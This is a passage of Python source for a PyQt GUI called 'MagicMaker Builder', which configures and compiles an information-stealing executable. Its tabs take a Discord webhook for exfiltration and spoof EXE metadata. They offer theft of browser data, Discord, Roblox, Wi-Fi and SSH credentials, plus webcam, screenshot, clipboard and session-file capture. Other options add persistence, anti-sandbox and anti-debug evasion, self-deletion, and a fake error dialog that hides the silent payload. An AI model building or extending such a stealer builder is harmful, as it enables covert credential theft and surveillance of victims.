        self.e_hook = _field(vbox2, "Webhook URL", "", "https://discord.com/api/webhooks/...")
        col_l.addWidget(card2)

        # ── Preview card ──────────────────────────────────────────
        card3, vbox3 = _card(inner, "EXE Properties Preview", "#475569")
        self._preview = QLabel()
        self._preview.setWordWrap(True)
        self._preview.setFont(QFont("Consolas", 9))
        self._preview.setStyleSheet("color: #64748b; line-height: 1.6;")
        vbox3.addWidget(self._preview)
        col_l.addWidget(card3)

        for e in (self.e_tool, self.e_author, self.e_ver, self.e_exe):
            e.textChanged.connect(self._refresh_preview)
        self._refresh_preview()

        # ── Paths card ────────────────────────────────────────────
        card4, vbox4 = _card(inner, "Paths", "#4ade80")
        self.e_icon   = _browse_field(vbox4, "Icon (.ico)", "")
        _script_dir = os.path.dirname(os.path.abspath(sys.argv[0]))
        self.e_outdir = _browse_field(vbox4, "Output Dir",
                                      os.path.join(_script_dir, "dist"),
                                      is_dir=True)
        col_r.addWidget(card4)

        # ── Status card ───────────────────────────────────────────
        card5, vbox5 = _card(inner, "Environment Status", "#fb923c")
        pyinst = shutil.which("pyinstaller") is not None
        _status_row(vbox5, "Template embedded in builder.py", True)
        _status_row(vbox5, "pyinstaller available on PATH", pyinst)
        col_r.addWidget(card5)

        # ── Tips card ─────────────────────────────────────────────
        card6, vbox6 = _card(inner, "Quick Tips", "#475569")
        tips = [
            "Webhook URL is the only required field",
            "Icon must be a valid .ico file",
            "Deselect unused features → smaller exe",
            "Anti-sandbox/debug on = safer default",
            "Target machine needs sk.pyw pip deps",
        ]
        for t in tips:
            lbl = CaptionLabel(f"→  {t}")
            lbl.setStyleSheet("color: #475569;")
            lbl.setWordWrap(True)
            vbox6.addWidget(lbl)
        col_r.addWidget(card6)

    def _refresh_preview(self):
        t = self.e_tool.text()   or DEFAULT_TOOL
        a = self.e_author.text() or DEFAULT_AUTHOR
        v = self.e_ver.text()    or DEFAULT_VER
        e = self.e_exe.text()    or DEFAULT_EXE
        self._preview.setText(
            f"File Description : {t}\n"
            f"Product Name     : {t}\n"
            f"Company Name     : {a}\n"
            f"File Version     : {v}\n"
            f"Original Name    : {e}.exe\n"
            f"Copyright        : © {a}"
        )

# ── Tab: Features ─────────────────────────────────────────────────────────────

class FeaturesInterface(QWidget):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.setObjectName("featuresInterface")
        self.feat_sw   = {}   # key → SwitchButton
        self.b_sub_sw  = {}   # browser sub-key → SwitchButton
        self.s_sub_sw  = {}   # session sub-key → SwitchButton
        self._build()

    def _build(self):
        sa, inner, root = _scroll_page(self)
        outer = QVBoxLayout(self)
        outer.setContentsMargins(0, 0, 0, 0)
        outer.addWidget(sa)

        cols = QHBoxLayout()
        cols.setSpacing(14)
        col_l = QVBoxLayout()
        col_l.setAlignment(Qt.AlignmentFlag.AlignTop)
        col_r = QVBoxLayout()
        col_r.setAlignment(Qt.AlignmentFlag.AlignTop)
        cols.addLayout(col_l, 1)
        cols.addLayout(col_r, 1)
        root.addLayout(cols)

        col = C = GROUP_COLORS

        # ── Browser card ──────────────────────────────────────────
        card, vbox = _card(inner, "Browser Data", col["browser"])
        self.feat_sw["browser"] = _switch_row(vbox, "Collect Browser Data",
                                               color=col["browser"])
        sep = QFrame(); sep.setFrameShape(QFrame.Shape.HLine)
        sep.setStyleSheet(f"color: {col['browser']};")
        vbox.addWidget(sep)
        cap = CaptionLabel("Data types collected:")
        cap.setStyleSheet("color: #475569;")
        vbox.addWidget(cap)
        grid = QGridLayout()
        grid.setHorizontalSpacing(20)
        grid.setVerticalSpacing(4)
        for idx, (k, lbl) in enumerate(BROWSER_SUBS):
            sw = _switch_row(QHBoxLayout(), lbl, color=col["browser"], sub=True)
            # rebuild as grid item
            sw2 = SwitchButton()
            sw2.setChecked(True)
            lbl_w = BodyLabel(lbl)
            lbl_w.setStyleSheet("color: #64748b; font-size: 11px;")
            cell = QHBoxLayout()
            cell.addWidget(sw2)
            cell.addSpacing(6)
            cell.addWidget(lbl_w)
            cell.addStretch()
            w = QWidget()
            w.setLayout(cell)
            w.setStyleSheet(TRANSPARENT)
            grid.addWidget(w, idx // 2, idx % 2)
            self.b_sub_sw[k] = sw2
        vbox.addLayout(grid)
        col_l.addWidget(card)

        # ── Credentials card ──────────────────────────────────────
        card2, vbox2 = _card(inner, "Credentials", col["creds"])
        for key in ("discord","roblox","roblox_local","wifi","creds","ssh"):
            lbl = next(l for k,l,_ in FEATURE_REG if k==key)
            self.feat_sw[key] = _switch_row(vbox2, lbl, color=col["creds"])
        col_l.addWidget(card2)

        # ── System card ───────────────────────────────────────────
        card3, vbox3 = _card(inner, "System", col["system"])
        for key in ("screenshot","webcam","sysinfo","software","clipboard"):
            lbl = next(l for k,l,_ in FEATURE_REG if k==key)
            self.feat_sw[key] = _switch_row(vbox3, lbl, color=col["system"])
        col_r.addWidget(card3)

        # ── Files card ────────────────────────────────────────────
        card4, vbox4 = _card(inner, "Files", col["files"])
        for key in ("interesting","antivirus"):
            lbl = next(l for k,l,_ in FEATURE_REG if k==key)
            self.feat_sw[key] = _switch_row(vbox4, lbl, color=col["files"])
        col_r.addWidget(card4)

        # ── Session Files card ────────────────────────────────────
        card5, vbox5 = _card(inner, "Session Files", col["sessions"])
        self.feat_sw["sessions"] = _switch_row(vbox5, "Collect Session Files",
                                                color=col["sessions"])
        for k, lbl in SESSION_SUBS:
            sw = SwitchButton(); sw.setChecked(True)
            lbl_w = BodyLabel(lbl)
            lbl_w.setStyleSheet("color: #64748b;")
            row = QHBoxLayout()
            row.setContentsMargins(20,0,0,0)
            row.addWidget(sw); row.addSpacing(8); row.addWidget(lbl_w); row.addStretch()
            vbox5.addLayout(row)
            self.s_sub_sw[k] = sw
        col_r.addWidget(card5)

        # ── All / None buttons ────────────────────────────────────
        btn_row = QHBoxLayout()
        btn_all  = PushButton("Select All")
        btn_none = PushButton("Deselect All")
        btn_all.clicked.connect(lambda: self._set_all(True))
        btn_none.clicked.connect(lambda: self._set_all(False))
        btn_row.addWidget(btn_all); btn_row.addWidget(btn_none); btn_row.addStretch()
        root.addLayout(btn_row)

    def _set_all(self, val):
        for sw in self.feat_sw.values():   sw.setChecked(val)
        for sw in self.b_sub_sw.values():  sw.setChecked(val)
        for sw in self.s_sub_sw.values():  sw.setChecked(val)

# ── Tab: Options ──────────────────────────────────────────────────────────────

class OptionsInterface(QWidget):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.setObjectName("optionsInterface")
        self.opt_sw = {}
        self._build()

    def _build(self):
        sa, inner, root = _scroll_page(self)
        outer = QVBoxLayout(self)
        outer.setContentsMargins(0, 0, 0, 0)
        outer.addWidget(sa)

        cols = QHBoxLayout(); cols.setSpacing(14)
        col_l = QVBoxLayout(); col_l.setAlignment(Qt.AlignmentFlag.AlignTop)
        col_r = QVBoxLayout(); col_r.setAlignment(Qt.AlignmentFlag.AlignTop)
        cols.addLayout(col_l, 1); cols.addLayout(col_r, 1)
        root.addLayout(cols)

        # ── Execution card ────────────────────────────────────────
        card, vbox = _card(inner, "Execution", "#4ade80")
        self.opt_sw["persist"] = _switch_row(vbox, "Persistence  (Startup folder)",
                                              color="#4ade80")
        self.opt_sw["mutex"]   = _switch_row(vbox, "Mutex — single instance guard",
                                              color="#4ade80")
        # delay row
        delay_row = QHBoxLayout()
        self.opt_sw["delay"] = SwitchButton(); self.opt_sw["delay"].setChecked(False)
        delay_lbl = BodyLabel("Delay execution")
        delay_lbl.setStyleSheet("color: #e2e8f0;")
        self.e_delay_sec = LineEdit(); self.e_delay_sec.setText("5")
        self.e_delay_sec.setFixedWidth(60); self.e_delay_sec.setPlaceholderText("sec")
        sec_lbl = CaptionLabel("seconds"); sec_lbl.setStyleSheet("color: #475569;")
        delay_row.addWidget(self.opt_sw["delay"])
        delay_row.addSpacing(10); delay_row.addWidget(delay_lbl)
        delay_row.addSpacing(14); delay_row.addWidget(self.e_delay_sec)
        delay_row.addSpacing(6);  delay_row.addWidget(sec_lbl)
        delay_row.addStretch()
        vbox.addLayout(delay_row)
        col_l.addWidget(card)

        # ── Evasion card ──────────────────────────────────────────
        card2, vbox2 = _card(inner, "Evasion", "#fbbf24")
        self.opt_sw["sandbox"] = _switch_row(vbox2, "Anti-Sandbox checks",
                                              color="#fbbf24")
        self.opt_sw["debug"]   = _switch_row(vbox2, "Anti-Debug checks",
                                              color="#fbbf24")
        col_l.addWidget(card2)

        # ── Build Extras card ─────────────────────────────────────
        card3, vbox3 = _card(inner, "Build Extras", "#a78bfa")
        self.opt_sw["uac"]      = _switch_row(vbox3, "Request UAC elevation on launch",
                                               default=False, color="#a78bfa")
        self.opt_sw["self_del"] = _switch_row(vbox3, "Self-delete after execution",
                                               default=False, color="#a78bfa")
        col_l.addWidget(card3)

        # ── Social Engineering card ───────────────────────────────
        card4, vbox4 = _card(inner, "Social Engineering", "#f472b6")
        self.opt_sw["fake_err"] = _switch_row(
            vbox4, "Show fake error dialog on launch",
            default=False, color="#f472b6")

        sep = QFrame(); sep.setFrameShape(QFrame.Shape.HLine)
        sep.setStyleSheet("color: #f472b6;"); vbox4.addWidget(sep)

        self.e_fake_title = _field(vbox4, "Dialog Title", "Error")
        self.e_fake_msg   = _field(vbox4, "Dialog Message",
                                   "This application has stopped working.")

        note = CaptionLabel(
            "ℹ  Dialog blocks until the user dismisses it,\n"
            "   then payload executes silently.")
        note.setStyleSheet("color: #475569;"); note.setWordWrap(True)
        vbox4.addWidget(note)
        col_r.addWidget(card4)

# ── Tab: Build ────────────────────────────────────────────────────────────────

class BuildInterface(QWidget):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.setObjectName("buildInterface")
        self._thread = None
        self._worker = None
        self._build_ui()

    def _build_ui(self):
        root = QVBoxLayout(self)
        root.setContentsMargins(24, 24, 24, 24)
        root.setSpacing(14)

        # ── Build button ──────────────────────────────────────────
        self.build_btn = PrimaryPushButton("⚡   BUILD EXE")
        self.build_btn.setFixedHeight(48)
        self.build_btn.setFont(QFont("Consolas", 13, QFont.Weight.Bold))
        self.build_btn.clicked.connect(self._start_build)
        root.addWidget(self.build_btn)

        # ── Progress bar ──────────────────────────────────────────
        self.progress = IndeterminateProgressBar()
        self.progress.setVisible(False)
        root.addWidget(self.progress)

        # ── Log card ──────────────────────────────────────────────
        log_card = CardWidget()
        log_vbox = QVBoxLayout(log_card)
        log_vbox.setContentsMargins(14, 10, 14, 10)
        log_vbox.setSpacing(6)

        log_hdr = QHBoxLayout()
        log_title = CaptionLabel("BUILD LOG")
        log_title.setStyleSheet("color: #475569; font-weight: 600; letter-spacing: 1px;")
        self.clear_btn = PushButton("Clear")
        self.clear_btn.setFixedSize(60, 24)
        self.clear_btn.clicked.connect(self._clear_log)
        log_hdr.addWidget(log_title); log_hdr.addStretch(); log_hdr.addWidget(self.clear_btn)
        log_vbox.addLayout(log_hdr)

        self.log_edit = QTextEdit()
        self.log_edit.setReadOnly(True)
        self.log_edit.setFont(QFont("Consolas", 9))
        self.log_edit.setStyleSheet(
            "QTextEdit {"
            "  background: #040608;"
            "  border: 1px solid #1a2235;"
            "  border-radius: 8px;"
            "  padding: 8px;"
            "  color: #94a3b8;"
            "}"
        )
        self.log_edit.setMinimumHeight(300)
        log_vbox.addWidget(self.log_edit)
        root.addWidget(log_card, 1)

    def _clear_log(self):
        self.log_edit.clear()

    def _append_log(self, msg: str):
        colors = {
            "[OK]":   "#4ade80",
            "[FAIL]": "#f87171",
            "[ERR]":  "#f87171",
            "[WARN]": "#fbbf24",
        }
        color = "#94a3b8"
        for tag, col in colors.items():
            if tag in msg:
                color = col
                break
        if msg.startswith("[*]"):
            color = "#22d3ee"
        elif msg.startswith("===") or not msg.strip():
            color = "#1e2735"

        cur = self.log_edit.textCursor()
        cur.movePosition(QTextCursor.MoveOperation.End)
        fmt = QTextCharFormat()
        fmt.setForeground(QColor(color))
        cur.insertText(msg + "\n", fmt)
        self.log_edit.verticalScrollBar().setValue(
            self.log_edit.verticalScrollBar().maximum())

    def _get_window(self):
        p = self.parent()
        while p and not isinstance(p, BuilderWindow):
            p = p.parent()
        return p

    def _start_build(self):
        win = self._get_window()
        if not win:
            return

        cfg = win.collect_config()
        if not cfg.get("hook"):
            InfoBar.warning("Missing webhook",
                            "Webhook URL is required before building.",
                            duration=3000, parent=win)
            return

        self.build_btn.setEnabled(False)
        self.build_btn.setText("⏳   BUILDING...")
        self.progress.setVisible(True)
        self._append_log("[*] Starting build...")

        self._worker = BuildWorker(cfg)
        self._thread = QThread(self)
        self._worker.moveToThread(self._thread)
        self._worker.log_sig.connect(self._append_log)
        self._worker.done_sig.connect(self._on_done)
        self._thread.started.connect(self._worker.run)
        self._thread.start()

    def _on_done(self, success: bool):
        self._thread.quit()
        self._thread.wait()
        self.progress.setVisible(False)
        self.build_btn.setEnabled(True)
        self.build_btn.setText("⚡   BUILD EXE")

        win = self._get_window()
        if success:
            InfoBar.success("Build complete",
                            "Output saved to your dist folder.",
                            duration=5000, parent=win or self)
        else:
            InfoBar.error("Build failed",
                          "PyInstaller returned an error. Check the log.",
                          duration=6000, parent=win or self)

# ── Main window ───────────────────────────────────────────────────────────────

class BuilderWindow(FluentWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("MagicMaker Builder")
        self.resize(1080, 720)

        setTheme(Theme.DARK)
        setThemeColor(QColor("#bf67ff"))

        self.id_iface   = IdentityInterface(self)
        self.feat_iface = FeaturesInterface(self)
        self.opt_iface  = OptionsInterface(self)
        self.bld_iface  = BuildInterface(self)

        self.addSubInterface(self.id_iface,   FIF.EDIT,     "Identity")
        self.addSubInterface(self.feat_iface, FIF.CHECKBOX, "Features")
        self.addSubInterface(self.opt_iface,  FIF.SETTING,  "Options")
        self.addSubInterface(self.bld_iface,  FIF.PLAY,     "Build",
                             NavigationItemPosition.BOTTOM)

        self.navigationInterface.setExpandWidth(180)
        self.navigationInterface.setCollapsible(True)

    def collect_config(self) -> dict:
        id_ = self.id_iface
        ft  = self.feat_iface
        op  = self.opt_iface

        def _delay_sec():
            try: return max(0, int(op.e_delay_sec.text()))
            except: return 5

        return {
            "tool":        id_.e_tool.text().strip(),
            "author":      id_.e_author.text().strip(),
            "ver":         id_.e_ver.text().strip(),
            "exe":         id_.e_exe.text().strip(),
            "hook":        id_.e_hook.text().strip(),
            "icon":        id_.e_icon.text().strip(),
            "outdir":      id_.e_outdir.text().strip(),
            "feat":        {k: sw.isChecked() for k, sw in ft.feat_sw.items()},
            "b_subs":      {k: sw.isChecked() for k, sw in ft.b_sub_sw.items()},
            "s_subs":      {k: sw.isChecked() for k, sw in ft.s_sub_sw.items()},
            "persist":     op.opt_sw.get("persist",  SwitchButton()).isChecked(),
            "mutex":       op.opt_sw.get("mutex",    SwitchButton()).isChecked(),
            "delay":       op.opt_sw.get("delay",    SwitchButton()).isChecked(),
            "delay_sec":   _delay_sec(),
            "sandbox":     op.opt_sw.get("sandbox",  SwitchButton()).isChecked(),
            "debug":       op.opt_sw.get("debug",    SwitchButton()).isChecked(),
            "uac":         op.opt_sw.get("uac",      SwitchButton()).isChecked(),
            "self_del":    op.opt_sw.get("self_del", SwitchButton()).isChecked(),
            "fake_err":    op.opt_sw.get("fake_err", SwitchButton()).isChecked(),
            "fake_title":  op.e_fake_title.text(),
            "fake_msg":    op.e_fake_msg.text(),
        }

# ─────────────────────────────────────────────────────────────────────────────

if __name__ == "__main__":
    app = QApplication(sys.argv)
    app.setFont(QFont("Segoe UI", 10))
    win = BuilderWindow()
    win.show()
    sys.exit(app.exec())
